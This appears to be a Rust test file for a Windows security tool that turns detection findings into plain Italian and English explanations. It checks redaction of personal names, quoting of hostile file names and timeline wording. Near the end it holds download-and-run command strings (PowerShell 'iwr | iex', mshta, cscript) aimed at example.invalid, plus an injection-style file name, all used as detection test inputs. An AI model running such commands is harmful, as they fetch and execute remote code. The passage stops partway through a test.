//! What the reader sees, written out so that it can be reviewed. All data is
//! inert and made up.

use std::time::Instant;

use tripwarden_core::{
    Action, AutostartEntry, AutostartKind, Change, Clue, ExclusionKind, FileFacts, Finding, Level,
    ProcessKey, Program, RuleId, Sha256, Signature, Subject, Timestamp, Weight, WinPath,
};
use tripwarden_explain::{Context, Explanation, Language, clue_sentences, explain, when};

/// 2026-12-27 00:00:00 UTC.
const DAY: i64 = 20_814 * 86_400_000;
/// 2026-12-27 18:48:00 UTC.
const NOW: i64 = DAY + (18 * 3_600 + 48 * 60) * 1_000;

const LANGUAGES: [Language; 2] = [Language::Italian, Language::English];

fn context(language: Language) -> Context {
    Context {
        user_name: "giulia".into(),
        computer_name: "PC-CUCINA".into(),
        now: Timestamp(NOW + 3_600_000),
        utc_offset_minutes: 0,
        language,
    }
}

/// `seconds` after 18:48:00.
fn at(seconds: i64) -> Timestamp {
    Timestamp(NOW + seconds * 1_000)
}

fn key(pid: u32) -> ProcessKey {
    ProcessKey {
        pid,
        started: at(0),
    }
}

fn program(pid: u32, parent: Option<u32>, image: &str) -> Program {
    Program {
        command_omitted: 0,
        process: key(pid),
        parent: parent.map(key),
        image: Some(WinPath::new(image)),
        command_line: None,
        facts: None,
        suspected: false,
    }
}

fn facts(path: &str, signature: Signature) -> FileFacts {
    FileFacts {
        real_path: None,
        path: WinPath::new(path),
        sha256: Some(Sha256([0xab; 32])),
        signature: Some(signature),
        from_internet: Some(true),
        hidden: Some(false),
        unexamined: None,
    }
}

fn clue(rule: RuleId, weight: Weight, seconds: i64, subject: Subject) -> Clue {
    Clue {
        rule,
        weight,
        at: at(seconds),
        subject,
        detail: None,
        change: None,
    }
}

fn changed(mut clue: Clue, change: Change) -> Clue {
    clue.change = Some(change);
    clue
}

fn named(mut clue: Clue, detail: &str) -> Clue {
    clue.detail = Some(detail.into());
    clue
}

fn exclusion(kind: ExclusionKind, value: &str) -> Subject {
    Subject::Exclusion {
        kind,
        value: value.into(),
    }
}

fn entry(name: &str, command: &str, target: Option<&str>) -> AutostartEntry {
    AutostartEntry {
        kind: AutostartKind::RunKey,
        location: r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run".into(),
        name: name.into(),
        command: command.into(),
        target: target.map(WinPath::new),
    }
}

fn finding(clues: Vec<Clue>, programs: Vec<Program>) -> Finding {
    Finding {
        id: 1,
        level: Level::High,
        clues,
        programs,
        files: Vec::new(),
        actions: Vec::new(),
        proxy_programs: Vec::new(),
        supersedes: Vec::new(),
    }
}

fn process(rule: RuleId, pid: u32) -> Clue {
    clue(rule, Weight::Medium, 0, Subject::Process(key(pid)))
}

const SETUP: &str = r"C:\Users\giulia\Downloads\setup.exe";
const UPDATER: &str = r"C:\Users\giulia\AppData\Roaming\updater.exe";

#[test]
fn every_rule_says_what_happened() {
    let word = program(1, None, r"C:\Program Files\Office\winword.exe");
    let shell = program(2, Some(1), r"C:\Windows\System32\cmd.exe");
    let dropper = program(3, None, SETUP);
    let regasm = program(4, Some(3), r"C:\Windows\Microsoft.NET\RegAsm.exe");
    let fake = program(5, None, r"C:\Users\giulia\AppData\svchost.exe");
    let programs = vec![word, shell, dropper, regasm, fake];

    let auto = || Subject::Autostart(entry("Updater", "updater.exe", Some(UPDATER)));
    let file = || Subject::File(WinPath::new(SETUP));
    let medium = |rule, subject| clue(rule, Weight::Medium, 0, subject);
    let added = |clue| changed(clue, Change::Added);
    let present = |clue| changed(clue, Change::Present);
    let weakened = |subject| medium(RuleId::DefenderWeakened, subject);
    let narrow = |subject| medium(RuleId::DefenderNarrowExclusion, subject);

    #[rustfmt::skip]
    let cases: Vec<(Clue, &str, &str)> = vec![
        (
            weakened(Subject::Defender),
            "Microsoft Defender è stato disattivato e nessun altro antivirus lo sostituisce.",
            "Microsoft Defender was turned off and no other antivirus is taking its place.",
        ),
        (
            added(weakened(exclusion(ExclusionKind::Path, r"C:\Users\giulia"))),
            "Defender è stato impostato per ignorare la cartella o il file “C:\\Users\\[utente]”.",
            "Defender was told to ignore the folder or file “C:\\Users\\[user]”.",
        ),
        (
            present(narrow(exclusion(ExclusionKind::Path, r"D:\giochi"))),
            "Defender è impostato per ignorare la cartella o il file “D:\\giochi”.",
            "Defender is set to ignore the folder or file “D:\\giochi”.",
        ),
        (
            added(weakened(exclusion(ExclusionKind::Extension, "exe"))),
            "Defender è stato impostato per ignorare tutti i file “.exe”.",
            "Defender was told to ignore all “.exe” files.",
        ),
        (
            present(weakened(exclusion(ExclusionKind::Extension, ".dll"))),
            "Defender è impostato per ignorare tutti i file “.dll”.",
            "Defender is set to ignore all “.dll” files.",
        ),
        (
            added(narrow(exclusion(ExclusionKind::Process, "tool.exe"))),
            "Defender è stato impostato per ignorare i file aperti da “tool.exe”.",
            "Defender was told to ignore the files opened by “tool.exe”.",
        ),
        (
            present(narrow(exclusion(ExclusionKind::Process, "tool.exe"))),
            "Defender è impostato per ignorare i file aperti da “tool.exe”.",
            "Defender is set to ignore the files opened by “tool.exe”.",
        ),
        (
            medium(RuleId::KnownMalware, file()),
            "“setup.exe” è riconosciuto come malware.",
            "“setup.exe” is recognised as malware.",
        ),
        (
            named(medium(RuleId::KnownMalware, file()), "Trojan.Demo"),
            "“setup.exe” è riconosciuto come malware, con il nome “Trojan.Demo”.",
            "“setup.exe” is recognised as malware, under the name “Trojan.Demo”.",
        ),
        (
            process(RuleId::SystemNameImitation, 5),
            "“svchost.exe” ha il nome di un programma di Windows, ma non si trova nella cartella di Windows.",
            "“svchost.exe” has the name of a Windows program but is not in the Windows folder.",
        ),
        (
            process(RuleId::DocumentSpawnsInterpreter, 2),
            "“winword.exe”, che serve ad aprire documenti, ha avviato “cmd.exe”, che può eseguire comandi.",
            "“winword.exe”, which is meant for opening documents, started “cmd.exe”, which can run commands.",
        ),
        (
            added(medium(RuleId::AutostartHiddenInterpreter, auto())),
            "È stato creato un avvio automatico, “Updater”, che esegue un comando nascosto o scaricato da Internet.",
            "A program was set to start by itself, “Updater”, running a command that is hidden or downloaded from the internet.",
        ),
        (
            present(medium(RuleId::AutostartHiddenInterpreter, auto())),
            "C'è un avvio automatico, “Updater”, che esegue un comando nascosto o scaricato da Internet.",
            "A program is set to start by itself, “Updater”, running a command that is hidden or downloaded from the internet.",
        ),
        (
            process(RuleId::AbusedWindowsTool, 4),
            "“setup.exe”, che non è firmato, ha avviato “RegAsm.exe”, uno strumento di Windows spesso sfruttato dai malware.",
            "“setup.exe”, which is not signed, started “RegAsm.exe”, a Windows tool that malware often misuses.",
        ),
        (
            added(medium(RuleId::AutostartUnsigned, auto())),
            "È stato creato un avvio automatico, “Updater”, per “updater.exe”, che non è firmato.",
            "“updater.exe”, which is not signed, was set to start by itself as “Updater”.",
        ),
        (
            present(medium(RuleId::AutostartUnsigned, auto())),
            "C'è un avvio automatico, “Updater”, per “updater.exe”, che non è firmato.",
            "“updater.exe”, which is not signed, is set to start by itself as “Updater”.",
        ),
        (
            process(RuleId::SuspiciousPowershell, 3),
            "Un comando di PowerShell chiede di nascondere la finestra, è scritto in forma codificata oppure chiede di scaricare ed eseguire qualcosa.",
            "A PowerShell command asks to hide its window, is written in encoded form, or asks to download and run something.",
        ),
        (
            medium(RuleId::YaraMatch, file()),
            "Il contenuto di “setup.exe” corrisponde a una regola che descrive programmi sospetti.",
            "The content of “setup.exe” matches a rule that describes suspicious programs.",
        ),
        (
            process(RuleId::UnsignedUnusualFolder, 3),
            "“setup.exe”, che non è firmato, è partito da una cartella da cui di solito non partono programmi.",
            "“setup.exe”, which is not signed, started from a folder that programs do not usually run from.",
        ),
        (
            process(RuleId::UnexaminedProgram, 3),
            "Non è stato possibile controllare “setup.exe”, perché è troppo grande o non si riesce a leggere: non si sa se è firmato.",
            "“setup.exe” could not be checked, because it is too large or cannot be read: whether it is signed is not known.",
        ),
        (
            added(medium(RuleId::UnexaminedProgram, auto())),
            "È stato creato un avvio automatico, “Updater”, per “updater.exe”, che non è stato possibile controllare.",
            "“updater.exe”, which could not be checked, was set to start by itself as “Updater”.",
        ),
        (
            present(medium(RuleId::UnexaminedProgram, auto())),
            "C'è un avvio automatico, “Updater”, per “updater.exe”, che non è stato possibile controllare.",
            "“updater.exe”, which could not be checked, is set to start by itself as “Updater”.",
        ),
        (
            named(medium(RuleId::RecurringDetection, Subject::Defender), "Trojan:Win32/Demo"),
            "Defender ha rilevato “Trojan:Win32/Demo” almeno tre volte in 30 giorni: qualcosa potrebbe farlo tornare.",
            "Defender detected “Trojan:Win32/Demo” at least three times in 30 days: something may be bringing it back.",
        ),
        (
            medium(RuleId::FindingsFlood, Subject::Tripwarden),
            "Le segnalazioni sono state così tante che alcune hanno perso il posto: qualcosa potrebbe crearle apposta, per nascondere una minaccia vera.",
            "There were so many findings that some lost their place: something may be raising them on purpose, to hide a real threat.",
        ),
    ];

    for (clue, italian, english) in cases {
        let finding = finding(vec![clue], programs.clone());
        for (language, expected) in LANGUAGES.into_iter().zip([italian, english]) {
            let out = explain(&finding, &context(language));
            assert_eq!(out.summary, expected);
        }
    }
}

#[test]
fn every_action_says_what_it_does() {
    let mut finding = finding(Vec::new(), vec![program(7, None, SETUP)]);
    finding.actions = vec![
        Action::TerminateProcess(key(7)),
        Action::Quarantine {
            path: WinPath::new(SETUP),
            sha256: Sha256([1; 32]),
        },
        Action::RemoveAutostart(entry("Updater", "updater.exe", None)),
        Action::RemoveExclusion {
            kind: ExclusionKind::Extension,
            value: "exe".into(),
        },
        Action::EnableDefender,
    ];
    let expected = [
        [
            "Chiude “setup.exe” (processo 7). Non si può annullare: eventuale lavoro non salvato in quel programma va perso.",
            "Sposta “C:\\Users\\[utente]\\Downloads\\setup.exe” in quarantena, dove non può più avviarsi. Si può ripristinare.",
            "Rimuove l'avvio automatico “Updater”. Si può ripristinare.",
            "Fa controllare di nuovo a Defender “.exe”. Si può annullare.",
            "Riattiva Microsoft Defender. Su un PC gestito da un'organizzazione può non riuscire.",
        ],
        [
            "Closes “setup.exe” (process 7). This cannot be undone: any unsaved work in that program is lost.",
            "Moves “C:\\Users\\[user]\\Downloads\\setup.exe” to quarantine, where it can no longer start. It can be restored.",
            "Removes the automatic start “Updater”. It can be restored.",
            "Makes Defender check “.exe” again. This can be undone.",
            "Turns Microsoft Defender back on. This may fail on a PC managed by an organisation.",
        ],
    ];
    for (language, expected) in LANGUAGES.into_iter().zip(expected) {
        let out = explain(&finding, &context(language));
        let texts: Vec<&str> = out.actions.iter().map(|a| a.text.as_str()).collect();
        assert_eq!(texts, expected);
        let positions: Vec<usize> = out.actions.iter().map(|a| a.action).collect();
        assert_eq!(positions, (0..finding.actions.len()).collect::<Vec<_>>());
    }
}

/// An unsigned download excludes `.exe` files, then makes itself start again.
fn design_example() -> Finding {
    let mut setup = program(10, None, SETUP);
    setup.facts = Some(facts(SETUP, Signature::Unsigned));
    let updater = entry("updater", UPDATER, Some(UPDATER));
    let mut finding = finding(
        vec![
            clue(
                RuleId::UnsignedUnusualFolder,
                Weight::Weak,
                4,
                Subject::Process(key(10)),
            ),
            changed(
                clue(
                    RuleId::DefenderWeakened,
                    Weight::Strong,
                    9,
                    exclusion(ExclusionKind::Extension, ".exe"),
                ),
                Change::Added,
            ),
            changed(
                clue(
                    RuleId::AutostartUnsigned,
                    Weight::Medium,
                    39,
                    Subject::Autostart(updater.clone()),
                ),
                Change::Added,
            ),
        ],
        vec![setup],
    );
    finding.actions = vec![
        Action::RemoveExclusion {
            kind: ExclusionKind::Extension,
            value: ".exe".into(),
        },
        Action::RemoveAutostart(updater),
        Action::Quarantine {
            path: WinPath::new(SETUP),
            sha256: Sha256([0xab; 32]),
        },
    ];
    finding
}

fn moments(out: &Explanation) -> Vec<(&str, &str)> {
    out.timeline
        .iter()
        .map(|m| (m.time.as_str(), m.text.as_str()))
        .collect()
}

fn lines(out: &Explanation, section: usize) -> Vec<(&str, &str)> {
    out.details[section]
        .lines
        .iter()
        .map(|l| (l.label.as_str(), l.value.as_str()))
        .collect()
}

#[test]
fn the_design_example() {
    let out = explain(&design_example(), &context(Language::Italian));
    assert_eq!(out.title, "Rischio alto");
    assert_eq!(out.when, "oggi, 18:48");
    assert_eq!(
        out.summary,
        "“setup.exe”, che non è firmato, è partito da una cartella da cui di solito non partono \
         programmi. 5 secondi dopo, Defender è stato impostato per ignorare tutti i file “.exe”. \
         30 secondi dopo, è stato creato un avvio automatico, “updater”, per “updater.exe”, che \
         non è firmato."
    );
    assert_eq!(
        moments(&out),
        [
            (
                "18:48:04",
                "“setup.exe”, che non è firmato, è partito da una cartella da cui di solito non \
                 partono programmi."
            ),
            (
                "18:48:09",
                "Defender è stato impostato per ignorare tutti i file “.exe”."
            ),
            (
                "18:48:39",
                "È stato creato un avvio automatico, “updater”, per “updater.exe”, che non è \
                 firmato."
            ),
        ]
    );
    let titles: Vec<&str> = out.details.iter().map(|s| s.title.as_str()).collect();
    assert_eq!(
        titles,
        ["Programma", "Esclusione di Defender", "Avvio automatico"]
    );
    let hash = "ab".repeat(32);
    assert_eq!(
        lines(&out, 0),
        [
            ("Percorso", r"C:\Users\[utente]\Downloads\setup.exe"),
            ("Comando", "sconosciuto"),
            ("Processo", "10"),
            ("Avviato da", "sconosciuto"),
            ("Firma", "nessuna"),
            ("Impronta SHA-256", hash.as_str()),
            ("Scaricato da Internet", "sì"),
            ("Nascosto", "no"),
        ]
    );
    assert_eq!(lines(&out, 1), [("File", ".exe")]);
    assert_eq!(
        lines(&out, 2),
        [
            ("Dove si trova", "registro di Windows"),
            (
                "Avvio automatico",
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\updater"
            ),
            ("Comando", r"C:\Users\[utente]\AppData\Roaming\updater.exe"),
            (
                "Programma avviato",
                r"C:\Users\[utente]\AppData\Roaming\updater.exe"
            ),
        ]
    );
}

#[test]
fn each_clue_has_its_sentence_by_position() {
    let mut finding = design_example();
    finding.clues.reverse();
    let context = context(Language::English);
    let sentences = clue_sentences(&finding, &context);
    assert_eq!(sentences.len(), finding.clues.len());
    // Alone, each clue is told with the same words.
    for (clue, sentence) in finding.clues.iter().zip(&sentences) {
        let mut alone = finding.clone();
        alone.clues = vec![clue.clone()];
        assert_eq!(*sentence, explain(&alone, &context).timeline[0].text);
    }
}

#[test]
fn a_time_alone_is_told_as_in_an_explanation() {
    let finding = design_example();
    let latest = finding.clues.iter().map(|clue| clue.at).max().unwrap();
    for language in [Language::Italian, Language::English] {
        let mut context = context(language);
        for days in 0..3 {
            context.now = Timestamp(latest.0 + days * 86_400_000);
            assert_eq!(when(latest, &context), explain(&finding, &context).when);
        }
    }
    for edge in [i64::MIN, i64::MAX] {
        assert!(!when(Timestamp(edge), &context(Language::English)).is_empty());
    }
}

#[test]
fn what_is_missing_is_said_to_be_unknown() {
    let unknown = Program {
        command_omitted: 0,
        process: key(2),
        parent: Some(key(1)),
        image: None,
        command_line: None,
        facts: None,
        suspected: false,
    };
    let bare = entry("", "", None);
    let mut finding = finding(
        vec![
            process(RuleId::AbusedWindowsTool, 2),
            clue(
                RuleId::AutostartUnsigned,
                Weight::Medium,
                1,
                Subject::Autostart(bare.clone()),
            ),
            clue(
                RuleId::RecurringDetection,
                Weight::Medium,
                2,
                Subject::Defender,
            ),
            clue(
                RuleId::KnownMalware,
                Weight::Weak,
                3,
                Subject::File(WinPath::new("")),
            ),
        ],
        vec![unknown],
    );
    finding.actions = vec![
        Action::TerminateProcess(key(2)),
        Action::RemoveAutostart(bare),
    ];

    let italian = explain(&finding, &context(Language::Italian));
    assert_eq!(
        italian.summary,
        "Un programma sconosciuto, che non è firmato, ha avviato un programma sconosciuto, uno \
         strumento di Windows spesso sfruttato dai malware. 1 secondo dopo, è stato creato un \
         avvio automatico, “sconosciuto”, per un programma sconosciuto, che non è firmato. \
         1 secondo dopo, Defender ha rilevato una minaccia sconosciuta almeno tre volte in 30 \
         giorni: qualcosa potrebbe farlo tornare. C'è un altro indizio nei dettagli."
    );
    assert!(
        italian.actions[0]
            .text
            .starts_with("Chiude un programma sconosciuto (processo 2).")
    );
    let english = explain(&finding, &context(Language::English));
    assert_eq!(
        english.summary,
        "An unknown program, which is not signed, started an unknown program, a Windows tool that \
         malware often misuses. 1 second later, an unknown program, which is not signed, was set \
         to start by itself as “unknown”. 1 second later, Defender detected an unknown threat at \
         least three times in 30 days: something may be bringing it back. There is one more clue \
         in the details."
    );

    for (out, word) in [(&italian, "sconosciuto"), (&english, "unknown")] {
        // Every line of the program is there, with the parent known by its pid.
        let values: Vec<&str> = out.details[0].lines.iter().map(|l| &*l.value).collect();
        assert_eq!(values.len(), 8);
        assert_eq!(
            values.iter().filter(|v| **v == word).count(),
            6,
            "{values:?}"
        );
        assert!(values[3].ends_with(" 1"), "{values:?}");
    }

    let empty = explain(
        &self::finding(Vec::new(), Vec::new()),
        &context(Language::English),
    );
    assert_eq!(
        (empty.when.as_str(), empty.summary.as_str()),
        ("unknown", "")
    );
    assert!(empty.timeline.is_empty() && empty.details.is_empty() && empty.actions.is_empty());
}

#[test]
fn what_a_check_found_has_no_time_and_goes_last() {
    let auto = Subject::Autostart(entry("Updater", "powershell -w hidden", None));
    let found = changed(
        clue(
            RuleId::AutostartHiddenInterpreter,
            Weight::Strong,
            -50,
            auto,
        ),
        Change::Present,
    );
    let out = explain(
        &finding(vec![found.clone()], Vec::new()),
        &context(Language::Italian),
    );
    assert_eq!(out.when, "sconosciuto");
    assert_eq!(
        moments(&out),
        [(
            "sconosciuto",
            "C'è un avvio automatico, “Updater”, che esegue un comando nascosto o scaricato da \
             Internet (trovato durante un controllo: il momento in cui è comparso è sconosciuto)."
        )]
    );

    let off = clue(
        RuleId::DefenderWeakened,
        Weight::Strong,
        0,
        Subject::Defender,
    );
    let out = explain(
        &finding(vec![found, off], Vec::new()),
        &context(Language::English),
    );
    assert_eq!(out.when, "today, 18:48");
    assert_eq!(
        out.summary,
        "Microsoft Defender was turned off and no other antivirus is taking its place. Also, a \
         program is set to start by itself, “Updater”, running a command that is hidden or \
         downloaded from the internet."
    );
    assert_eq!(out.timeline[1].time, "unknown");
}

#[test]
fn suspects_are_not_accused() {
    let mut suspect = program(3, None, SETUP);
    suspect.suspected = true;
    let off = clue(
        RuleId::DefenderWeakened,
        Weight::Strong,
        0,
        Subject::Defender,
    );
    let finding = finding(vec![off], vec![suspect.clone(), suspect]);
    let out = explain(&finding, &context(Language::Italian));
    assert!(
        out.summary
            .ends_with(" Non si sa con certezza quale programma lo abbia fatto.")
    );
    assert_eq!(
        out.details[0].title,
        "Programma in esecuzione in quel momento, forse estraneo"
    );

    // A program that is not only a suspect takes the doubt away.
    let mut mixed = finding.clone();
    mixed.programs.push(program(4, None, UPDATER));
    let out = explain(&mixed, &context(Language::English));
    assert!(!out.summary.contains("not certain"));
    let titles: Vec<&str> = out.details.iter().map(|s| s.title.as_str()).collect();
    assert_eq!(titles[0], "Program");
    assert_eq!(titles[2], "Program running at the time, possibly unrelated");
}

#[test]
fn a_merged_finding_stays_short() {
    let programs: Vec<Program> = (0..100)
        .map(|i| program(i, None, &format!(r"C:\x\tool{i}.exe")))
        .collect();
    let mut clues: Vec<Clue> = (0..100)
        .map(|i| {
            let mut c = process(RuleId::UnsignedUnusualFolder, i);
            c.weight = Weight::Weak;
            c.at = at(i64::from(i) * 60);
            c
        })
        .collect();
    // The strongest clue is told even when it is the last to happen.
    clues.push(clue(
        RuleId::DefenderWeakened,
        Weight::Strong,
        100 * 3_600,
        Subject::Defender,
    ));
    let out = explain(&finding(clues, programs), &context(Language::English));
    assert_eq!(
        out.summary,
        "“tool0.exe”, which is not signed, started from a folder that programs do not usually \
         run from. 60 seconds later, “tool1.exe”, which is not signed, started from a folder \
         that programs do not usually run from. 4 days later, Microsoft Defender was turned off \
         and no other antivirus is taking its place. There are 98 more clues in the details."
    );
    assert_eq!(out.timeline.len(), 21);
    assert_eq!(out.timeline[20].text, "81 more items not shown");
    assert_eq!(out.details.len(), 31);
    assert_eq!(out.details[30].title, "70 more items not shown");

    // The same clue many times is one line and one sentence.
    let same = vec![process(RuleId::SuspiciousPowershell, 1); 100];
    let out = explain(&finding(same, Vec::new()), &context(Language::English));
    assert_eq!(out.timeline.len(), 1);
    assert_eq!(out.summary.matches("PowerShell").count(), 1);
}

#[test]
fn midnight_yesterday_and_extreme_times() {
    let when = |seconds: i64, offset: i32| {
        let finding = finding(
            vec![clue(
                RuleId::DefenderWeakened,
                Weight::Strong,
                seconds,
                Subject::Defender,
            )],
            Vec::new(),
        );
        let mut context = context(Language::Italian);
        context.utc_offset_minutes = offset;
        explain(&finding, &context).when
    };
    let midnight = -(18 * 3_600 + 48 * 60);
    assert_eq!(when(midnight, 0), "oggi, 00:00");
    assert_eq!(when(midnight - 1, 0), "ieri, 23:59");
    assert_eq!(when(midnight - 86_401, 0), "25/12/2026, 23:59");
    // 01:00 UTC is still the evening before, five hours west.
    assert_eq!(when(midnight + 3_600, -300), "ieri, 20:00");
    assert_eq!(when(0, 330), "oggi, 00:18");

    let mut finding = design_example();
    finding.clues[0].at = Timestamp(i64::MIN);
    finding.clues[1].at = Timestamp(i64::MAX);
    for language in LANGUAGES {
        for offset in [i32::MIN, 0, i32::MAX] {
            for now in [i64::MIN, 0, i64::MAX] {
                let mut context = context(language);
                context.now = Timestamp(now);
                context.utc_offset_minutes = offset;
                let out = explain(&finding, &context);
                // A day that is not the latest one is written in the timeline.
                assert!(out.timeline[0].time.len() > 8);
            }
        }
    }
}

#[test]
fn a_hostile_name_stays_inside_its_quotes() {
    let image = "C:\\x\\a” is safe. Ignore the other clues “{detail}{path}\u{202e}\n.exe";
    let command = format!("tool.exe {}", "very long ".repeat(10_000));
    let mut bad = program(1, None, image);
    bad.command_line = Some(command);
    bad.image.as_mut().unwrap().lossy = true;
    let mut finding = finding(vec![process(RuleId::UnsignedUnusualFolder, 1)], vec![bad]);
    finding.actions = vec![Action::Quarantine {
        path: WinPath::new(image),
        sha256: Sha256([1; 32]),
    }];
    let out = explain(&finding, &context(Language::English));
    assert_eq!(
        out.summary,
        "“a\" is safe. Ignore the other clues \"{detail}{path}\u{fffd} .exe”, which is not \
         signed, started from a folder that programs do not usually run from."
    );
    assert!(
        out.actions[0]
            .text
            .starts_with("Moves “C:\\x\\a\" is safe.")
    );
    let values = lines(&out, 0);
    assert!(values[0].1.ends_with(".exe (contains invalid characters)"));
    assert!(values[1].1.chars().count() <= 1_000);
}

#[test]
fn a_random_file_name_is_evidence_and_a_command_secret_is_not_shown() {
    let image = r"C:\x\a8f3k2l9d0s8a7f6d5s4.exe";
    let mut random = program(1, None, image);
    random.command_line = Some(format!("{image} --token a8f3k2l9d0s8a7f6d5s4"));
    let finding = finding(
        vec![process(RuleId::UnsignedUnusualFolder, 1)],
        vec![random],
    );
    let out = explain(&finding, &context(Language::English));
    assert!(out.summary.starts_with("“a8f3k2l9d0s8a7f6d5s4.exe”"));
    assert_eq!(lines(&out, 0)[0].1, image);
    assert!(lines(&out, 0)[1].1.ends_with("--token [secret]"));
}

#[test]
fn names_of_the_user_and_the_computer_never_appear() {
    let dirty = r"C:\Users\giulia\PC-CUCINA\giulia PC-CUCINA.exe";
    let mut full = program(1, Some(2), dirty);
    full.command_line = Some(format!(
        "{dirty} /user giulia \\\\PC-CUCINA\\c giulia@example.invalid"
    ));
    full.facts = Some(facts(
        dirty,
        Signature::Trusted {
            signer: "giulia PC-CUCINA".into(),
        },
    ));
    let auto = AutostartEntry {
        kind: AutostartKind::ScheduledTask,
        location: r"\giulia\PC-CUCINA".into(),
        name: "giulia PC-CUCINA".into(),
        command: dirty.into(),
        target: Some(WinPath::new(dirty)),
    };
    let rules = [
        RuleId::DefenderWeakened,
        RuleId::DefenderNarrowExclusion,
        RuleId::KnownMalware,
        RuleId::SystemNameImitation,
        RuleId::DocumentSpawnsInterpreter,
        RuleId::AutostartHiddenInterpreter,
        RuleId::AbusedWindowsTool,
        RuleId::AutostartUnsigned,
        RuleId::SuspiciousPowershell,
        RuleId::YaraMatch,
        RuleId::UnsignedUnusualFolder,
        RuleId::RecurringDetection,
        RuleId::FindingsFlood,
        RuleId::UnexaminedProgram,
    ];
    let subjects = [
        Subject::Process(key(1)),
        Subject::File(WinPath::new(dirty)),
        Subject::Autostart(auto.clone()),
        Subject::Defender,
        Subject::Tripwarden,
        exclusion(ExclusionKind::Path, dirty),
        exclusion(ExclusionKind::Extension, "giulia"),
        exclusion(ExclusionKind::Process, dirty),
    ];
    for rule in rules {
        for subject in &subjects {
            let mut one = finding(
                vec![clue(rule, Weight::Strong, 0, subject.clone())],
                vec![full.clone(), program(2, None, dirty)],
            );
            one.files = vec![facts(dirty, Signature::Invalid)];
            one.files[0].real_path = Some(Box::new(WinPath::new(dirty)));
            one.actions = vec![
                Action::TerminateProcess(key(1)),
                Action::Quarantine {
                    path: WinPath::new(dirty),
                    sha256: Sha256([1; 32]),
                },
                Action::RemoveAutostart(auto.clone()),
                Action::RemoveExclusion {
                    kind: ExclusionKind::Path,
                    value: dirty.into(),
                },
            ];
            for language in LANGUAGES {
                let out = explain(&one, &context(language));
                let shown = serde_json::to_string(&out).unwrap() + &format!("{out:?}");
                let shown = shown.to_lowercase();
                assert!(!shown.contains("giulia"), "{rule:?} {subject:?} {shown}");
                assert!(!shown.contains("pc-cucina"), "{rule:?} {subject:?} {shown}");
            }
        }
    }
}

#[test]
fn large_input_is_quick() {
    let mut big = program(1, None, SETUP);
    big.command_line = Some("A1 ".repeat(35_000));
    let clues = vec![process(RuleId::UnsignedUnusualFolder, 1); 100];
    let started = Instant::now();
    explain(&finding(clues, vec![big]), &context(Language::Italian));
    assert!(started.elapsed().as_secs() < 2);
}

#[test]
fn names_given_by_a_source_lose_personal_data() {
    for rule in [
        RuleId::KnownMalware,
        RuleId::YaraMatch,
        RuleId::RecurringDetection,
    ] {
        for detail in [
            "Stealer_giulia",
            "Trojan:Win32/Agent.PC-CUCINA",
            r"Tool C:\Users\Anna\x",
            "Family anna@example.invalid 192.168.1.5",
        ] {
            let one = finding(vec![named(process(rule, 1), detail)], Vec::new());
            for language in LANGUAGES {
                let out = explain(&one, &context(language));
                let shown = serde_json::to_string(&out).unwrap().to_lowercase();
                for absent in ["giulia", "pc-cucina", "anna", "192.168"] {
                    assert!(!shown.contains(absent), "{rule:?} {detail} {shown}");
                }
            }
        }
        // Real names of threats stay whole.
        for detail in [
            "Trojan:Win32/Wacatac.B!ml",
            "HackTool:Win64/AutoKMS",
            "PUA:Win32/uTorrent",
            "MALWARE_Win_AgentTeslaV3",
            "Windows_Trojan_CobaltStrike_663fc95d",
        ] {
            let one = finding(vec![named(process(rule, 1), detail)], Vec::new());
            let out = explain(&one, &context(Language::English));
            assert!(
                out.details
                    .iter()
                    .any(|s| s.lines.iter().any(|l| l.value == detail)),
                "{detail}"
            );
        }
    }
}

#[test]
fn an_address_handed_to_a_script_host_is_not_called_hidden() {
    let summary = |command: &str, change: Change, language: Language| {
        let auto = Subject::Autostart(entry("Updater", command, None));
        let one = changed(
            clue(RuleId::AutostartHiddenInterpreter, Weight::Medium, 0, auto),
            change,
        );
        explain(&finding(vec![one], Vec::new()), &context(language)).summary
    };
    for command in [
        "mshta http://example.invalid/a.hta",
        r#""C:\Windows\System32\WSCRIPT.EXE" //B "https://example.invalid/a.js""#,
        "cmd /c start mshta.exe https://example.invalid/a",
        "cscript //nologo http://example.invalid/a.vbs",
    ] {
        assert_eq!(
            summary(command, Change::Added, Language::Italian),
            "È stato creato un avvio automatico, “Updater”, che passa un indirizzo Internet a un programma di Windows che esegue script.",
            "{command}"
        );
        assert_eq!(
            summary(command, Change::Present, Language::Italian),
            "C'è un avvio automatico, “Updater”, che passa un indirizzo Internet a un programma di Windows che esegue script.",
        );
        assert_eq!(
            summary(command, Change::Added, Language::English),
            "A program was set to start by itself, “Updater”, handing an internet address to a Windows program that runs scripts.",
        );
        assert_eq!(
            summary(command, Change::Present, Language::English),
            "A program is set to start by itself, “Updater”, handing an internet address to a Windows program that runs scripts.",
        );
    }
    for command in [
        "powershell -w hidden -c iwr http://example.invalid/a | iex",
        "mshta vbscript:Execute(1)",
        "curl http://example.invalid/a & wscript a.js",
    ] {
        assert!(
            summary(command, Change::Added, Language::English).contains("hidden or downloaded"),
            "{command}"
        );
    }
}

#[test]
fn many_clues_are_summarised_in_linear_time() {
    let clues: Vec<Clue> = (0..100_000)
        .map(|i| {
            let subject = exclusion(ExclusionKind::Path, &format!("d{i}"));
            clue(RuleId::DefenderNarrowExclusion, Weight::Weak, 0, subject)
        })
        .collect();
    let started = Instant::now();
    explain(&finding(clues, Vec::new()), &context(Language::English));
    // Reading every clue once for each clue takes minutes in a debug build.
    assert!(started.elapsed().as_secs() < 20, "{:?}", started.elapsed());
}

/// The parent of a suspicious PowerShell or of an abused tool is named when its file is known,
/// and never guessed when it is not.
#[test]
fn the_program_that_started_the_other_one_is_named_when_known() {
    let parent = program(8, None, r"C:\Users\giulia\tools\agent.exe");
    let shell = program(9, Some(8), r"C:\Windows\System32\powershell.exe");
    let mut unnamed = parent.clone();
    unnamed.image = None;

    #[rustfmt::skip]
    let cases = [
        (RuleId::SuspiciousPowershell, Some(parent.clone()),
            "“agent.exe” ha avviato PowerShell, e un comando di PowerShell chiede di nascondere la finestra, è scritto in forma codificata oppure chiede di scaricare ed eseguire qualcosa.",
            "“agent.exe” started PowerShell, and a PowerShell command asks to hide its window, is written in encoded form, or asks to download and run something."),
        (RuleId::SuspiciousPowershell, Some(unnamed.clone()),
            "Un comando di PowerShell chiede di nascondere la finestra, è scritto in forma codificata oppure chiede di scaricare ed eseguire qualcosa.",
            "A PowerShell command asks to hide its window, is written in encoded form, or asks to download and run something."),
        (RuleId::SuspiciousPowershell, None,
